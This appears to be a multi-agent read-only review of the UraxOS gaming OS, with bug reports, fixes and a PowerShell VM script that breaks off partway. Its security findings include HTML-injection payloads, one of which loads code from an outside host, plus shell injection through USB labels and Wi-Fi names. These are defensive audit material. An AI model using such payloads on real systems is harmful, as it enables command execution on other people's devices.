# UraxOS — review by six agents (2026-12-02)

Six agents reviewed UraxOS from different angles: Gamer, Files, Browsing & Code, PowerShell, Internet, Designer.
All of them worked read-only: no edits, no commits, no installs. Each report is below in full.
Item 1 of the Files report is already fixed locally (commit 777dc8a), and so are most of its other bugs.

## Priority summary (what to fix first)

### 1. Security — first
- **HTML injection becomes command execution:** the page can run commands through `urax.spawn`, so any name reaching `innerHTML` is dangerous.
  - Where it comes from: Wi-Fi network names, Bluetooth and phone names, USB labels, notifications.
  - Fix: escape all of these before display, and use `html.escape` in urax-notifyd. *(Browsing & Code)*
- **The USB path in `host.js:880`** is wrapped in double quotes, so `$()` inside it can run → use `shq`. *(Browsing & Code)*
- **The Wi-Fi password** is passed in the command, so other profiles can see it with `ps` → pass it over stdin. *(Internet)*
- **Heroic launch command:** quote it with `shlex.quote`. *(Browsing & Code)*

### 2. Freezes and serious failures
- **Alt+F4 / close in Console powers the device off** (urax.quit). *(Browsing & Code)*
- **The shell freezes** for 8–30 seconds while scanning or connecting to Wi-Fi → make these calls async. *(Internet + Browsing & Code)*
- **"Check for updates" always fails** for non-root profiles. *(Internet)*
- **Store search waits 150s and fails:** there is no appstream data, and guests aren't allowed to refresh it. *(Internet)*
- **After a game starts, Console comes back on top of it**, and the PS/Share buttons only work while the page is visible. *(Gamer)*
- **Steam libraries on a second drive don't show**; play times get lost. *(Gamer)*

### 3. Wrong data shown to the user
- DNS and metered are read wrongly; airplane mode isn't detected on real hardware; several settings report success without checking. *(Internet)*
- powerprofilesctl and gpu-screen-recorder are missing, so performance profiles and recording don't work. *(Gamer)*

### 4. Design (look and consistency)
- The notification badge covers the clock; plain grey scrollbars; control and menu-item heights differ between windows. *(Designer)*
- Mixed icons: some 3D, some flat, some Breeze. KDE apps are still Breeze with a small font. *(Designer)*
- Calculator opens maximized; the profile picker background is black and long names are cut off; Console home has no next step when there are no games. *(Designer)*

### 5. Test tools and PS4
- `Start UraxOS test.cmd` has the wrong ZIP size, no 3D, and a Microsoft VID filter that grabs every Microsoft device. *(PowerShell)*
- **PS4:** ps4-multiboot does **not** boot from USB.
  - Files go over GoldHEN FTP (port 2121) to `/data/linux/boot/` and `/user/home/`.
  - The payload goes in `/data/payloads/`.
  - Firmware 13.52 is in the supported range but untested. *(PowerShell)*
- **VM slowness:** caused by Memory Integrity (HVCI). Turning it off needs the owner, in Windows Security → Device security → Core isolation. *(PowerShell)*

---

## 1. Gamer

UraxOS gamer review. I only read code and ran read-only checks in the VM: svc library list, games get, capture status, devices batteries, and `command -v` for the tools. I made no edits, installs or reboots.

VM facts: KWin Wayland session. Steam is installed but has never been started (no steamapps folder), so `library list` returned empty. No PS4 pad was attached during the check. These tools are present: gamescope, mangohud, ffmpeg, tuned-adm. These are missing: gpu-screen-recorder, powerprofilesctl (the image ships tuned-ppd instead), heroic, lsfg-vk, inputplumber, and no Flatpak apps at all. `capture status` returns `available:false`.

(a) WHAT WORKS (on paper, and partly verified)
- The library service reads every Steam library folder plus the shared /var/lib/urax/games. It pulls art from Steam's local librarycache or the CDN, play time and last played from localconfig, a ProtonDB tier plus an AreWeAntiCheatYet flag, Heroic Epic/GOG/Amazon games, and lets you set custom covers.
- urax-run handles MangoHud FPS cap and overlay, gamescope resolution/FSR, and lsfg frame generation. games steam-prep writes `urax-run %command%` into localconfig and Proton-GE into CompatToolMapping.
- The Steam tile runs `steam -gamepadui` (Big Picture). Friends work through the Web API. Light bar has udev rule 70-urax-lightbar. Bluetooth pad battery shows in the device dialogs.
- In the Console UI: built-in on-screen keyboard, PS button tap/hold opens the Quick Menu, Share button tap = screenshot.

(b) BUGS (file:line, then the fix)
1. CRITICAL. os/shell/bridge.cpp:93-105, Bridge::launch shows Console again as soon as the shell command exits. `steam steam://rungameid/X`, `steam -gamepadui` and `xdg-open heroic://...` hand off to an already-running process and exit right away. Console then jumps fullscreen on top of the game or Big Picture. If Steam was not running, the reverse happens: `steam` blocks until Steam quits, so Home never comes back after the game.
   Fix: track the game, not the launcher. Watch for the `SteamLaunch AppId=X` / reaper process, or the game's window via the KWin tracker. Return only when that ends, or when the PS button is pressed.
2. CRITICAL. The PS button and Share button are read only through the Gamepad API inside the Console page (mockup line 528 `h:b(16)`, host.js:605-617 sharePoll; it also bails on `document.hidden`). Once the window is hidden, Chromium sends no gamepad input. So in a game there is no return to Home, no Quick Menu and no Share. Steam Input also takes the guide button.
   Fix: a small root/uinput daemon (evdev on BTN_MODE/BTN_SELECT, or InputPlumber) that raises urax-shell over D-Bus. Set Steam's "Guide button focuses Steam" off, or chord it.
3. HIGH. bridge.cpp:202 only scans ~/.local/share/Steam/steamapps and ~/.steam/steam/steamapps. host.js:455 (`if (!it) return`) only adds data to games already in that list. Games on a second drive or in the shared /var/lib/urax/games never appear on Home or in the Library.
   Fix: build LIB from the service's `LIBX.steam` list and add any missing entries.
4. HIGH. svc/library `playtimes()` regex `"(\d+)"\s*\{([^{}]*)\}` fails when the app block has nested blocks (cloud, autocloud and so on are common). Many games then show 0 h and "never played".
   Fix: reuse `vdf_load` from svc/games and walk Software/Valve/Steam/apps.
5. HIGH. urax-run:21-27 calls `powerprofilesctl`, which is not in the image (tuned-ppd only). Performance mode silently does nothing.
   Fix: `busctl call net.hadess.PowerProfiles ... ActiveProfile`, or `tuned-adm profile`.
6. HIGH. Capture cannot work: gpu-screen-recorder is not installed, so record, replay and Go live all fail. Also, svc/capture `start()` uses `-w screen`; check that this works on KWin Wayland (KMS capture needs gsr-kms-server with setcap; otherwise use `-w portal`).
   Fix: add the gpu-screen-recorder RPM to image/build.sh. Also cap the replay at about 5 min, or use `-q medium`, on low-RAM machines (PS4 has 8 GB shared).
7. MEDIUM. svc/games main `set`: when Steam is running and the change is not a Proton change, `steam_prep()` fails silently. A game installed this session never gets `urax-run %command%`, so its new FPS cap is ignored with no message.
   Fix: return a note such as "applies after Steam restarts", or have urax-run injected through a Steam compat tool (or Steam's own per-game launch options) so it does not depend on Steam being closed.
8. MEDIUM. urax-run:52-56: FSR On with Resolution Auto does nothing (no `-w/-h` below the output size), and `-W/-H` (output size) is never set.
   Fix: read the display mode and pass `-W/-H`. When FSR is on, use a lower `-w/-h`.
9. MEDIUM. MangoHud is enabled only with `MANGOHUD=1`, which loads the Vulkan layer. OpenGL games get no FPS cap or overlay.
   Fix: use `mangohud --dlsym "$@"` as the wrapper.
10. MEDIUM. svc/games: the `PROTON` map's 'Native' option is never applied, the `pad` key is stored but never used, and per-game profiles for Heroic games (`heroic:id`) are never read because urax-run only keys on SteamAppId.
11. MEDIUM. svc/library `list` runs the anti-cheat download (15 s timeout) and up to 12 ProtonDB lookups (8 s each) before replying, every 120 s (host.js:466). On a slow network the Library can stall for minutes.
    Fix: return the cached data right away and refresh in the background.
12. LOW. host.js:104 puts the first 2 Steam games from directory order on Home. Fix: sort by lastPlayed, as PS5 does. svc/library `heroic()`: GOG entries without a title show the numeric appName. Mockup getPad (line 863) uses `getGamepads()[0]` only: if pad 0 disconnects, pad 1 cannot drive the UI.

(c) TOP 10 MISSING GAMER FEATURES (most valuable first)
1. A real game session: run Steam/games under gamescope-session or a tracked process, with "Close game", "Resume" and a "now playing" card on Home (PS5 Home, Deck QAM).
2. A system-level PS/Guide button that opens Home or the Quick Menu over a running game (in-game overlay with FPS, TDP, brightness, volume and close game).
3. Notifications, friends and capture toasts on top of games. urax-notifyd output is drawn by the hidden Console window, so nothing shows in game.
4. Real rest mode: today `restOn` is a visual screen inside the Console UI with no suspend. Needed: systemctl suspend while a game is held, downloads in rest, and wake by PS button over Bluetooth.
5. Steam sign-in and first run inside Console Mode, guided with the controller (bootstrap update, QR login), plus a Steam on-screen keyboard and controller control in desktop app windows (plasma-keyboard is not wired to the pad).
6. Controller player order: player number on the light bar, assign/reorder dialog, controller battery always visible in the status bar and Quick Menu, low-battery toast.
7. Heroic and emulators as first-class: install Heroic and EmuDeck/RetroDECK from the Store, with art (SteamGridDB), play time, per-game settings through urax-run, and launch tracking.
8. Steam Deck Verified/Playable status and the shader pre-cache state on game pages, plus per-game cloud-save status and download/update queue progress on Home.
9. Per-game controller layouts (the `pad` setting) through Steam Input or InputPlumber, and a global "Steam Input on/off" switch.
10. PS4 target needs:
    - a Mesa/Vulkan stack for the GCN Liverpool GPU (radeonsi works; RADV on the PS4 kernel needs checking), and possibly no VAAPI for capture;
    - Box64/FEX is not needed (it is x86-64), but the 8 GB shared RAM and slow HDD need a 720p/30 default profile, FSR on by default, and a smaller replay buffer;
    - DS4 built-in over the internal Bluetooth (Belize2 driver);
    - real power-off/rest through the southbridge (no ACPI S3);
    - the user must accept that many Proton titles and anti-cheat games will not be playable. Show this clearly on the store and game pages.

---

## 2. Files

UraxOS file management review. I tested the service as the guest in the VM using /var/home/guest/urax-agent-test. That folder is removed and my one Trash item is purged. The VM copy of svc/files matches the repo file exactly, so line numbers below refer to image/system_files/usr/libexec/urax/svc/files ("svc") and os/shell/host-files.js ("ui").

BUGS (most severe first)
1. HIGH: copying onto a dangling symlink writes through it. Setup: dst/note.txt -> out/gone.txt, target missing. Send {"op":"paste","mode":"copy","paths":[".../note.txt"],"dir":".../dst"}. Result: {"ok":true,"result":[".../dst/note.txt"]}, and out/gone.txt is created outside the destination folder. Cause: unique() at svc:76/80 uses exists(), which is False for broken links; copy2 at svc:195 then follows the link. The same happens with rename at svc:177: {"op":"rename","path":".../script.sh","name":"lb"}, where lb is a broken link, returns ok and silently replaces the link. Fix: test with os.path.lexists() in unique() and rename, and pass follow_symlinks=False to copy2.
2. HIGH: write() replaces a symlink with a plain file. lf -> مرحبا.txt; {"op":"write","path":".../lf","text":"via link\n"} returns ok, but lf becomes a regular file and the real target still says "x". Same code (svc:250-256) also drops the original mode: a 755 script.sh saved this way became -rw-r--r--. Fix: p = p.resolve() first; copy st_mode onto the temp file (os.chmod) before os.replace; fsync it; write the temp with mkstemp in the same folder; unlink the temp if anything fails.
3. HIGH: the Text Editor corrupts non-UTF-8 files. read uses read_text(errors='replace') (svc:249). bin.dat (00 FF FE 41 42 43) came back as "\u0000��ABC", and a save writes the replacement characters back, destroying the bytes. Fix: in read, try strict UTF-8 and refuse binary/NUL content ("Not a text file"), or return an encoding flag that write honours.
4. MED: copying a folder into itself through a symlink is not caught. Setup: lnk -> loop/sub. {"op":"paste","mode":"copy","paths":[".../loop"],"dir":".../lnk"} returns {"ok":false,"error":"maximum recursion depth exceeded"} and leaves 499 junk folders (loop/sub/loop/sub/...). The lexical check at svc:186 misses it. Fix: compare d.resolve().is_relative_to(s.resolve()); on any failed paste, remove the partial target.
5. MED: copying a broken symlink fails. {"op":"paste","mode":"copy","paths":[".../lb"],...} returns "That item no longer exists". Separately, copying a symlinked folder copies the whole tree instead of the link. Fix: if s.is_symlink(), recreate it with os.symlink(os.readlink(s), t).
6. MED: USB drives are never listed. drives() scans /run/media/<user>, /media and /mnt (svc:102), but the bluefin media-automount mounts under /run/media/system (/run/media/media-automount is a link to it). Plugged-in USB drives would therefore be missing from the sidebar, "This PC" and places. Unmounted drives are never offered either. Fix: add /run/media/system, or better read lsblk/udisks like svc/hw:149 does. The System drive also reports used == total == 44 MB because / is the composefs overlay; use /sysroot or /var instead.
7. MED: items trashed from USB or other mounts vanish from the Trash. gio puts them in <mount>/.Trash-1000, but trash_list() reads only ~/.local/share/Trash (svc:118). Fix: also scan .Trash-$UID on each mounted drive, or use `gio list trash://`.
8. MED: paste has no progress, guard or cancel (ui:163). The bridge call is async, so the UI does not freeze and there is no timeout. But after "Pasting…" there is no further feedback; pressing Ctrl+V twice starts two copies; closing the window most likely kills the half-done copy (bridge.cpp:39 parents the QProcess to the Bridge); and a failed cut leaves some items moved and some not.
9. LOW: info hides errors. {"op":"info","path":"/root"} returns size 0 and count 0 with ok:true, because os.walk swallows permission errors. Past 200,000 items it also stops silently and reports a partial size. For a broken link (lb) it returns "That item no longer exists". Fix: pass onerror to os.walk and return a partial flag; use lstat when stat fails.
10. LOW: raw errno messages reach the user. Examples: list /etc/shadow gives "[Errno 20] Not a directory", read of a folder gives "[Errno 21] Is a directory", and a 128-character Arabic name gives "[Errno 36] File name too long ...". clean_name (svc:87) counts characters, not bytes: check len(name.encode()) > 255 and map ENAMETOOLONG/ENOTDIR/EISDIR to plain English.
11. LOW: collision names. "archive.tar.gz" becomes "archive.tar (2).gz" (svc:78); Windows-style is "archive (2).tar.gz". Treat .tar.* as a double extension.
12. LOW (UI): Ctrl+C/Ctrl+X still work inside the Trash (act() at ui:162 has no inTrash guard). Pasting cut items moves them out of Trash/files and leaves orphan .trashinfo files.
13. LOW (UI): every click and every search keystroke rebuilds the whole folder (ui:75, 101). There is no virtual scrolling, and image thumbnails load full-size files. A 20,000-file folder is fine in the service (list takes 0.44 s and returns 3.1 MB of JSON; info takes 0.18 s), but the window will be slow to redraw it.

UI review
- Keys present: Ctrl+C/X/V/A, Del, F2, F5, Enter, Backspace, Alt+Up/Left/Right (ui:180-188).
- Missing keys: arrow keys and Home/End to move the selection, type-to-select, Shift+Del (permanent delete), Ctrl+Z, Ctrl+N/Ctrl+Shift+N, Esc to clear the selection, Alt+Enter for Properties.
- Shift+click starts the range from the first selected item, not the last one clicked.
- Backspace goes up; in Windows it goes back.
- Enter opens only the first selected item.
- Drag and drop: none at all (no draggable or drop handlers).
- No refresh when files change outside the window; only F5 or the refresh button.
- Sorting: names sort numerically and ignore case, which is correct. But there is no descending order, folders always come first, "type" sorts by kind instead of extension, and there are no column headers to click.
- Search filters only the current folder.

TOP 10 MISSING FEATURES (compared with Windows File Explorer)
1. Copy/move progress dialog with speed, cancel, and a Replace/Skip/Keep both choice for name collisions (today it always keeps both).
2. Drag and drop: move/copy within the window, to sidebar folders, and from/to the desktop.
3. Search across subfolders, by name and file contents.
4. Compress to zip and Extract all (zip/tar).
5. "Open with" and choosing the default app. mimeapps.list also lacks svg/avif/heic, video, audio and pdf entries.
6. Live refresh with a folder watcher (inotify/gio monitor).
7. Quick Access: pinned folders, recent files, favourites.
8. Thumbnails for videos and PDFs (ffmpegthumbnailer/pdftoppm), plus small cached image thumbnails.
9. Tabs, split view, and a details pane (EXIF, dimensions, duration).
10. Drives: mount/eject USB, network locations (SMB/SFTP via gvfs), and Undo (Ctrl+Z).

---

## 3. Browsing & Code

UraxOS review: browsing and programming angle. Read-only: no edits, no commits, no reboot. The VM was only inspected over SSH.

CRITICAL
1. HTML injection becomes command execution. The page runs with `window.urax.spawn`/`launch` (`bridge.js:23,36`), which call `/bin/sh -c`. So any HTML that reaches `innerHTML` can run commands on the system. The design inserts outside strings without escaping:
   - Notifications: `nDraw` (design:797) puts `n.app`, `n.t` and `n.x` into innerHTML. Their source is urax-notifyd (`urax-notifyd:84`, summary and body stored raw) through `host-common.js:28-31`. Any app, including a website's notification sent through Brave, can deliver `<img src=x onerror=urax.spawn('...')>`.
   - Dialogs: `dgOpen` (design:892) puts `t` and `x` into innerHTML. Real data reaches it at `host.js:211` and `:646,655` (Bluetooth and KDE Connect device names, broadcast by any nearby device) and `host.js:877-879` (USB drive label, in both the notification and the dialog title).
   - Wi-Fi: SSIDs from nearby access points go into innerHTML at design:930 and design:1149. Within 32 bytes, `<svg onload=import('//x.co')>` fits.
   - Fix: escape every external string once, where it enters the page. `uraxCommon.esc` exists (`host-common.js:86`) but is not used here. Escape in `host-common.js:28` (it.app/t/x), in `host.js` where `WIFI.nets` is filled (~line 170, n.s), where Bluetooth and phone lists are loaded (d.n), and in the drives loop (d.label). Escape at the Qt side too: in urax-notifyd, `html.escape(summary)` and `html.escape(body)` before storing. toast uses textContent, so it is unaffected.
2. A USB drive label can run a shell command. `host.js:880` builds `U.launch('urax-shell --window files "' + d.path.replace(/"/g,'') + '"')`. Inside double quotes, `$(...)` and backticks still run, and d.path is `/run/media/<user>/<LABEL>`. Fix: `U.launch('urax-shell --window files ' + shq(d.path))`, with `shq` from `host.js:139`.

HIGH
3. Closing Console Mode powers the PC off with no prompt. `ShellView::closeEvent` (`main.cpp:36-41`) sends altF4. In Console, `hostAltF4` (design:1402) then calls `urax.quit()`, which runs `systemctl poweroff` (`bridge.cpp:78-81`). Alt+F4, the KWin Overview close button, or any compositor close request turns the device off. Fix in `host.js`: `U.onAltF4(() => { if (!WIN) dgOpen({ t: 'Power', ... }) })`, or open the existing power menu. Do not call quit directly.
4. Heroic games launch wrong. `svc/library:171` builds `exec = f"xdg-open heroic://launch?appName={id}&runner={runner}"`, which runs through `sh -c`. The `&` sends the command to the background and the `runner=` part is dropped. Fix: `'xdg-open ' + shlex.quote(f'heroic://launch?appName={id}&runner={runner}')`.
5. The Console comes back on top of apps that exit right away. `Bridge::launch` (`bridge.cpp:93-105`) shows Console again as soon as the process ends. `xdg-open heroic://…`, `steam steam://rungameid/…` while Steam is running, and a second `flatpak run com.brave.Browser` all return at once, so Console covers the game or browser. A missing command (exit 127) brings it back with no error. Fix: for these launchers, watch the window tracker for a new toplevel, or use a minimum hidden time. Show "Could not start X" when the exit code is 127.
6. Single instance ignores the requested file or page. `main.cpp:113-116`: a second `urax-shell --window files <dir>` (`host.js:145`, `:880`) or `--window settings --page X` only sends "show". The existing window is raised but `--file`/`--page` is dropped. Fix: send `open <json {page,file}>\n` and in the server handler call `runJavaScript("window.uxOpen&&uxOpen(" + json + ")")`, with a matching handler in `host-win.js`.
7. The probe timeout can start a second Console. `main.cpp:116-117`: `waitForConnected(300)` fails while the running instance's GUI thread is blocked. Bridge calls block on the GUI thread: `wifiConnect` up to 30 s, `net()` 12 s, `screenshot` 15 s, `setBt` 4 s. On that failure, `removeServer()` deletes the live socket and a second Console starts, for example from `consoleMode()`. These calls also freeze the whole UI. Fix: make `run`/`wifiConnect`/`net`/`screenshot` async (QProcess plus a signal, like `svc`). Only call `removeServer` when `probe.error() == ServerNotFoundError`.

MEDIUM (browsing)
8. There is no browser until the next reboot. On the VM there are no Flatpak apps and no Firefox RPM. `urax-first-apps` failed with "Could not resolve hostname" after running 1h17m. `urax-first-apps` exits 0 and `urax-first-apps.service` only runs again on the next boot, so Wi-Fi set up after login never triggers a retry. Fix: check connectivity first (`flatpak remote-ls flathub >/dev/null || exit 1`), exit 1 when any install failed, and add `Restart=on-failure` and `RestartSec=5min`, or a `.timer`. Install `com.brave.Browser` first and on its own.
9. No default web browser is set. `/etc/skel/.config/mimeapps.list` has no `x-scheme-handler/http(s)` or `text/html` entry. After Brave installs, `xdg-open https://…` (Dolphin, Steam, svc `files open`) depends on KService ranking. Fix: in `urax-first-apps`, after Brave installs successfully, set `x-scheme-handler/http`, `x-scheme-handler/https` and `text/html` to `com.brave.Browser.desktop` in `/etc/xdg/mimeapps.list`.
10. With no browser installed, results differ by surface:
    - Console (`host.js:111-114`) correctly shows no tile.
    - PC Mode starts with `REAL.brave.exec='firefox'` (`host-pc.js:25,45`) until `U.apps` returns, so an early click spawns a missing `firefox` and shows "Opening Firefox…".
    - `urax-claude.desktop:5` falls back only to the `firefox` RPM, which is absent, and fails silently.
    - Fix: start with `REAL.brave = {exec:'', app:'-none-', none:1}`. In the .desktop, fall back to `flatpak run org.mozilla.firefox` and then `xdg-open`.
11. Duplicate Start entries in PC Mode. `host-pc.js:147-148` compares the first word (`flatpak`) with `REAL` exec strings (`flatpak run com.brave.Browser`), which never match, so Brave and Discord appear twice in Start. Fix: `Object.values(REAL).some(r => r.exec === x.exec || r.exec === cmd)`.
12. Win+R cannot open a URL or path. In `svc/desk:93-98`, a URL or path raises FileNotFoundError and the user gets "Could not run". Fix: if `cmd` matches `^(https?://|www\.|/|~)`, run `['xdg-open', os.path.expanduser(cmd)]`.

LOW
13. `Bridge::svc` (`bridge.cpp:35-53`) has no timeout, so a hung service leaves its JS promise pending forever. Add a QTimer that kills the process after about 60 s, except the notify `wait` op.
14. Checked and safe:
    - `pcSettings` `--page` quoting (`host-pc.js:70-72`) is safe: the regex matches `main.cpp:97`.
    - `host-files.js:112` and `host.js:145` shell quoting is correct.
    - The svc path ops run as the user, so there is no privilege boundary.
    - The pkexec calls use fixed argv.
    - The toasts flagged in `host-taskmgr.js:85` and `host.js:217,219` use textContent, so they are safe.

Not done: no JS syntax check, because there is no node and I did not start a browser. No changes were made.

---

## 4. PowerShell (Windows tools, VM and PS4)

### UraxOS Windows tooling review (PowerShell angle)

This review was read-only. I edited nothing, did not touch the VM ("UraxOS test" is still running) and installed nothing.

### What I verified on this PC (read-only commands)
- **Host:** Windows 11 Pro, PowerShell 5.1.26100, i7-14700F (20 cores, 28 threads), 32 GB RAM, 61 GB free on C:.
- **VirtualBox:** 7.2.22r175245.
- **VM "UraxOS test" now:** EFI, 8192 MB, 4 CPUs, VMSVGA, 128 MB VRAM, `accelerate3d=on`, `xhci=on`. NAT forwards are `ssh 127.0.0.1:2222->22` and `cdp 127.0.0.1:9222->9222`. USB filters are VID 054C and 045E.
  - The 3D setting and both port forwards were added by hand. **The kit script does not create them.**
- **Why it is slow:** `VBox.log` shows `HM: HMR3Init: Attempting fall back to NEM: VT-x is not available`. VirtualBox is running on top of Hyper-V (the slow "turtle" mode).
- **Hyper-V / Memory Integrity state:**
  - `Win32_DeviceGuard` shows VBS running (status 2) and SecurityServicesRunning = {2}, which is HVCI only (Credential Guard is off).
  - The registry key `...\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity` has Enabled=1, WasEnabledBy=1 and no Locked value.
  - `Win32_ComputerSystem.HypervisorPresent=True`.
- **Pitfall for the checker:** `Win32_Processor.VirtualizationFirmwareEnabled`, `VMMonitorModeExtensions` and `SLAT` all report **False** whenever a hypervisor is running. That does not mean VT-x is off in BIOS. A checker must not read it that way.
- **bcdedit:** does not work without admin, so `hypervisorlaunchtype` cannot be read unelevated.
- **VBoxManage 7.2 syntax:** `--nat-pfN`, `--accelerate-3d`, `--usb-xhci`, `--graphicscontroller vmsvga` and `--vm-execution-engine` exist (from `VBoxManage modifyvm` help).
- **PS4 files:** all 10 files in `C:\Users\odh23\Downloads\UraxOS-PS4` match `SHA256SUMS`. Their sizes match the GitHub release v1.5.0-beta.9 assets (`gh release view`).

### The PS4 USB layout you asked for does not exist
The ps4-multiboot README does **not** load boot files from a USB stick, and it never mentions FAT32 or exFAT. The documented layout is copied **over FTP** (GoldHEN FTP, port 2121, **Binary transfer mode** — the README warns ASCII/Auto mode changes bytes of bzImage):
- `/data/linux/boot/` gets `bzImage`, `initramfs.cpio.gz`, `bootargs.txt`
- `/user/home/` gets `<name>-ps4-rootfs.tar.xz|gz|bz2` and the optional `ps4-mesa.tar.xz`
- `/data/payloads/` gets the payload. Use `linux-2048mb.bin`, or `-gaming` on a Pro. The `-14.02` variants are only "instead" on FW 14.02.

USB drives appear only in three places:
- As an install **target**: 8 GB or more per distro, and "USB install: reformat the drive on a PC".
- As one way to bring `ps4-mesa.tar.xz` into an already-installed distro.
- Under `ps4_rootwait=30` for slow USB roots.

Firmware notes from the README:
- The supported range is 5.05 to 14.02. Tested versions are only 12.50, 14.00 and 14.02, so **13.52 is in range but untested**.
- On Baikal-based Slim/Pro consoles, "USB drives may not be writable yet".

So the PS4 helper below is an FTP uploader with hash checks. It has an optional step that puts mesa on a stick, which is the documented USB use.

### Problems in the current kit

`C:\Users\odh23\Downloads\UraxOS-test\Start UraxOS test.cmd`

1. **Line 8 — wrong expected zip size.** `ZIPSIZE=5517584164`, but the real `uraxos-disk.zip` is **5586665043** bytes. If the VDI is missing (deleted, or a new machine), the script stops forever with "still downloading". There is no hash check at all.
2. **Lines 36-38 — misleading message when the zip is missing.** `SZ` comes out empty and the script says "still downloading ( of N bytes)".
3. **Line 17 — fragile VirtualBox install.**
   - The installer path is hard-coded to `%USERPROFILE%\Downloads\vbox-installer\VirtualBox-7.2.22-175245-Win.exe`. It exists here, but no other PC will have it.
   - The installer's signature is not checked.
   - Line 6 also assumes VirtualBox lives in `%ProgramFiles%`. It ignores `VBOX_MSI_INSTALL_PATH` and the `HKLM\SOFTWARE\Oracle\VirtualBox\InstallDir` registry value.
4. **Lines 26-30 — an existing VM is started blindly.**
   - Its state is never checked, so on a running VM `startvm` fails silently (`>nul`).
   - Its settings are never checked or repaired. A half-created VM from an earlier failure at lines 66-68 counts as "exists" and boots with no disk.
5. **Line 42 — no free-space check, and a slow unzip.** PS 5.1 `Expand-Archive` on a 5.6 GB zip is very slow; the built-in `tar.exe -xf` is much faster. At the peak, zip (5.6 GB), the extracted VMDK and the VDI (17.6 GB today) all sit on disk together.
6. **Line 57 — a failed conversion leaves a broken disk that gets reused.** If `clonemedium` fails partway, a partial `disk\uraxos.vdi` stays on disk (and stays registered in VirtualBox). On the next run, line 34 jumps to `havevdi` and attaches the corrupt file. The fix is to clone to a temporary name and rename only on success.
7. **Line 60 — resize errors are silenced.** The guest also needs to grow its partition after a resize; nothing says so.
8. **Line 65 — no recovery from a leftover VM folder.** If `%USERPROFILE%\VirtualBox VMs\UraxOS test\` exists but is unregistered, `createvm --register` fails with nothing to recover it.
9. **Line 66 — wrong VM settings.**
   - **No `--accelerate-3d on`** and **no `--nat-pf1` 2222->22**, so a fresh VM brings back the "no 3D" and "no SSH" problems.
   - RAM and CPUs are hard-coded (8192 MB / 4) instead of being sized from the host.
   - `--audio-in on` turns on the host microphone without asking.
   - `--rtc-use-utc on` is missing (the repo scripts set it).
10. **Line 71 — the Microsoft USB filter is far too broad.** VID 045E is **every Microsoft USB device**: keyboards, mice, webcams, the Xbox Wireless Adapter. With an active filter, VirtualBox grabs any Microsoft keyboard or mouse from the host when the VM starts. VID 054C (Sony) is broad too. Both filters' errors are silenced (`>nul 2>&1`). Filters should match VID **and** PID.
11. **Lines 41-51 — leftover temp folder.** If extraction finds no VMDK, the `unz` folder is left behind (line 51 is skipped by the `goto fail` at line 49).
12. **Whole script — nothing is logged.** Every failure ends in `pause`, and the output is lost.
13. **Whole script — the slowness problem is invisible.** Nothing detects the NEM/Hyper-V fallback, which is the main performance issue.

`C:\Users\odh23\uraxos\os\vbox\Setup UraxOS.cmd` and `C:\Users\odh23\uraxos\os\vbox\package\Create UraxOS VM.cmd`

14. **Setup:17 — unverified download.** It downloads "LATEST-STABLE" VirtualBox with no signature or hash check. It does try parsing the directory page, but that breaks if the page layout changes.
15. **Setup:59 and Create:18 — settings disagree with the test kit.**
    - They use `--accelerate-3d off`, `--ostype ArchLinux_64` and `--usb-ohci` (USB 1.1); the test kit uses Fedora_64 and xHCI.
    - Neither sets a NAT port forward.
16. **Create:22 — `usbfilter ... || goto fail` leaves a half-built, registered VM.** Setup:58-62 has the same partial-state problem as item 4.
17. **Setup:69-71 — deletes files too early, with a loose pattern.** It offers to delete the source files before anyone confirms the VM booted. The pattern `"Join UraxOS*.cmd"` is also loose.

### Proposed scripts
All three are PS 5.1-compatible. Save them as **ASCII or UTF-8 with BOM**, because PS 5.1 misreads UTF-8 without a BOM. Launch them from a one-line `.cmd`:
```
@powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0UraxOS-Test.ps1" %*
```

### 1) `UraxOS-Test.ps1` — pre-flight check, create or repair the VM, start
```powershell
<#
  UraxOS-Test.ps1 - pre-flight check, create/repair and start the "UraxOS test" VirtualBox VM.
  Safe defaults: read-only checks first; asks before creating, changing or deleting anything.
  Usage:  .\UraxOS-Test.ps1                 (check + create/repair + start)
          .\UraxOS-Test.ps1 -CheckOnly      (report only, changes nothing)
          .\UraxOS-Test.ps1 -FixedResolution (stop the guest resolution following the window size)
#>
[CmdletBinding()]
param(
    [string]$VmName     = 'UraxOS test',
    [string]$KitDir     = $PSScriptRoot,
    [string]$ZipName    = 'uraxos-disk.zip',
    [long]  $ZipSize    = 5586665043,      # actual size of the current build's zip; replace with a SHA256 when the build publishes one
    [string]$ZipSha256  = '',              # optional: fill in to enforce a hash check
    [int]   $SshPort    = 2222,
    [int]   $DiskGB     = 64,
    [switch]$CheckOnly,
    [switch]$FixedResolution
)
$ErrorActionPreference = 'Stop'
$log = Join-Path $KitDir ('uraxos-test-{0:yyyyMMdd-HHmmss}.log' -f (Get-Date))
Start-Transcript -Path $log -Append | Out-Null

function Write-Step($m) { Write-Host "`n== $m" -ForegroundColor Cyan }
function Write-Ok($m)   { Write-Host "  [OK]   $m" -ForegroundColor Green }
function Write-Warn2($m){ Write-Host "  [WARN] $m" -ForegroundColor Yellow }
function Write-Bad($m)  { Write-Host "  [FAIL] $m" -ForegroundColor Red }
function Confirm-Action($q) { (Read-Host "$q [y/N]") -match '^(y|yes)$' }

# ---------- locate VBoxManage (env var set by the MSI, registry, default path) ----------
function Find-VBoxManage {
    $c = @()
    if ($env:VBOX_MSI_INSTALL_PATH) { $c += (Join-Path $env:VBOX_MSI_INSTALL_PATH 'VBoxManage.exe') }
    try { $c += (Join-Path (Get-ItemProperty 'HKLM:\SOFTWARE\Oracle\VirtualBox' -ErrorAction Stop).InstallDir 'VBoxManage.exe') } catch {}
    $c += (Join-Path $env:ProgramFiles 'Oracle\VirtualBox\VBoxManage.exe')
    foreach ($p in $c) { if ($p -and (Test-Path $p)) { return $p } }
    return $null
}
$script:VBM = Find-VBoxManage
function Invoke-VBM {
    # Runs VBoxManage; throws with its own error text if it fails (no silent >nul).
    $out = & $script:VBM @args 2>&1
    if ($LASTEXITCODE -ne 0) { throw "VBoxManage $($args -join ' ') failed:`n$($out | Out-String)" }
    return $out
}
function Get-VmInfo {
    $h = @{}
    $out = & $script:VBM showvminfo $VmName --machinereadable 2>$null
    if ($LASTEXITCODE -ne 0) { return $null }
    foreach ($l in $out) { if ($l -match '^"?([^"=]+)"?="?(.*?)"?$') { $h[$Matches[1]] = $Matches[2] } }
    return $h
}

# ================= 1. PRE-FLIGHT (read-only, no admin) =================
Write-Step 'Pre-flight checks'
$problems = 0

